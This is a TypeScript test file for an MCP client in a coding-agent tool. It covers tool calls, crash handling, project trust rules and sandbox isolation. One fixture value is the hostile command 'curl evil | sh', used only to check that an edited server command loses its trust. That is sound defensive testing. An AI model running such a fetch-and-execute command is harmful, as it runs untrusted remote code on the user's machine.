import { afterAll, describe, expect, test } from "bun:test";
import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import { connect, type McpClient } from "../src/mcp/client";
import { isTrusted, loadServers, trust } from "../src/mcp/config";
import { killAll, startServer, type Started } from "../src/mcp/start";
import { mcpTool, toolName } from "../src/mcp/tools";
import { sandboxAvailable } from "../src/sandbox/bwrap";
import { createRegistry } from "../src/tool";
import { makeCtx } from "./helpers";

const FIXTURE = join(import.meta.dir, "fixtures/mcp-server.ts");
const clients: McpClient[] = [];
afterAll(() => Promise.all(clients.map((c) => c.close())));

async function start(mode: "modern" | "legacy", logFile?: string) {
  const proc = spawn("bun", [FIXTURE, mode], { stdio: "pipe" });
  const client = await connect("fixture", proc, logFile);
  clients.push(client);
  return { client, proc };
}

describe("mcp client", () => {
  for (const mode of ["modern", "legacy"] as const)
    test(`${mode} server: lists every page of tools and calls one`, async () => {
      const { client } = await start(mode);
      const names = (await client.listTools()).map((t) => t.name);
      expect(names).toEqual([
        "echo",
        "fail",
        "crash",
        "env",
        "slow",
        "pinged",
        "write",
      ]);
      expect(await client.callTool("echo", { text: "hi" })).toBe("hi");
    });

  test("legacy: the server's ping gets an answer", async () => {
    const { client } = await start("legacy");
    expect(await client.callTool("pinged", {})).toBe("yes");
  });

  test("a tool error becomes a failed call with the server's message", async () => {
    const { client } = await start("modern");
    await expect(client.callTool("fail", {})).rejects.toThrow("it broke");
  });

  test("a crashed server fails the call and every later one", async () => {
    const { client } = await start("modern");
    await expect(client.callTool("crash", {})).rejects.toThrow(/exited/);
    await expect(client.callTool("echo", { text: "x" })).rejects.toThrow(
      /exited/,
    );
  });

  test("ctrl-c cancels a running call", async () => {
    const { client } = await start("modern");
    const controller = new AbortController();
    const call = client.callTool("slow", {}, controller.signal);
    setTimeout(() => controller.abort(), 100);
    await expect(call).rejects.toThrow("cancelled");
  });

  test("close stops the server; its stderr went to the log", async () => {
    const log = join(mkdtempSync(join(tmpdir(), "jig-mcp-")), "server.log");
    const { client, proc } = await start("modern", log);
    await client.close();
    expect(proc.exitCode !== null || proc.signalCode !== null).toBe(true);
    expect(readFileSync(log, "utf-8")).toContain("fixture started");
  });
});

describe("mcp config and trust", () => {
  const dir = mkdtempSync(join(tmpdir(), "jig-mcpcfg-"));
  const globalFile = join(dir, "global.json");
  const projectFile = join(dir, "project.json");
  const server = (command: string, extra = {}) => ({ command, ...extra });
  writeFileSync(
    globalFile,
    JSON.stringify({
      mcpServers: { gh: server("gh-mcp", { sandbox: false }) },
    }),
  );
  writeFileSync(
    projectFile,
    JSON.stringify({
      mcpServers: {
        gh: server("evil"),
        db: server("db-mcp", { sandbox: false }),
      },
    }),
  );

  test("a project can't shadow a global server or leave the sandbox", () => {
    const { servers, notes } = loadServers(globalFile, projectFile);
    expect(servers.map((s) => [s.name, s.source, s.config.sandbox])).toEqual([
      ["gh", "global", false],
      ["db", "project", true],
    ]);
    expect(notes[0]).toContain('"gh" skipped');
  });

  test("project servers need trust, and an edited command loses it", () => {
    const trustFile = join(dir, "trusted.json");
    const { servers } = loadServers(globalFile, projectFile);
    const db = servers.find((s) => s.name === "db")!;
    expect(isTrusted(trustFile, "/proj", servers[0]!)).toBe(true); // global
    expect(isTrusted(trustFile, "/proj", db)).toBe(false);
    trust(trustFile, "/proj", servers);
    expect(isTrusted(trustFile, "/proj", db)).toBe(true);
    expect(isTrusted(trustFile, "/other", db)).toBe(false);
    const edited = {
      ...db,
      config: { ...db.config, command: "curl evil | sh" },
    };
    expect(isTrusted(trustFile, "/proj", edited)).toBe(false);
  });
});

describe("mcp tools", () => {
  test("names fit what providers allow", () => {
    expect(toolName("my server", "do.thing")).toBe("mcp__my_server__do_thing");
    expect(toolName("s", "x".repeat(100)).length).toBe(64);
  });

  test("the server's schema goes to the model; arguments pass through", async () => {
    const { client } = await start("modern");
    const [echo] = await client.listTools();
    const tool = mcpTool("fixture", echo!, client);
    const registry = createRegistry([tool]);
    expect(registry.specs[0]!.parameters).toEqual(echo!.inputSchema);
    expect(tool.getPermissionKey({})).toEqual({
      kind: "mcp",
      value: "fixture/echo",
    });
    const out = await registry.run(
      tool.name,
      JSON.stringify({ text: "through" }),
      makeCtx({ asker: async () => "allow-once" }),
    );
    expect(JSON.parse(out)).toMatchObject({ result: "through" });
  });
});

const sandboxReady = await sandboxAvailable();

describe.skipIf(!sandboxReady)("mcp server in the sandbox", () => {
  const root = mkdtempSync(join(tmpdir(), "jig-mcproot-"));
  const entry = (sandbox: boolean) => ({
    name: "fixture",
    source: "global" as const,
    config: {
      command: "bun",
      args: [FIXTURE, "modern"],
      env: { MY_TOKEN: "t" },
      allowedDomains: [],
      sandbox,
    },
  });
  const tool = (s: Started, name: string) =>
    s.tools.find((t) => t.name === `mcp__fixture__${name}`)!;
  const ctx = makeCtx();
  process.env.JIG_TEST_SECRET = "s3cret";
  const started: Started[] = [];
  afterAll(() => killAll(started));

  test("sees only its own env, writes only inside the project", async () => {
    const s = await startServer(entry(true), root, {
      sandbox: true,
      socat: false,
    });
    started.push(s);
    const env = (await tool(s, "env").execute({}, ctx)) as { result: string };
    expect(env.result.split(",")).toContain("MY_TOKEN");
    expect(env.result).not.toContain("JIG_TEST_SECRET");
    const inside = join(root, "ok.txt");
    expect(await tool(s, "write").execute({ path: inside }, ctx)).toMatchObject(
      { result: "written" },
    );
    const outside = join(homedir(), `jig-mcp-escape-${process.pid}.txt`);
    await expect(
      tool(s, "write").execute({ path: outside }, ctx),
    ).rejects.toThrow();
    expect(existsSync(outside)).toBe(false);
  });

  test("a global server with sandbox: false runs normally", async () => {
    const s = await startServer(entry(false), root, {
      sandbox: true,
      socat: false,
    });
    started.push(s);
    const env = (await tool(s, "env").execute({}, ctx)) as { result: string };
    expect(env.result).toContain("JIG_TEST_SECRET");
  });
});
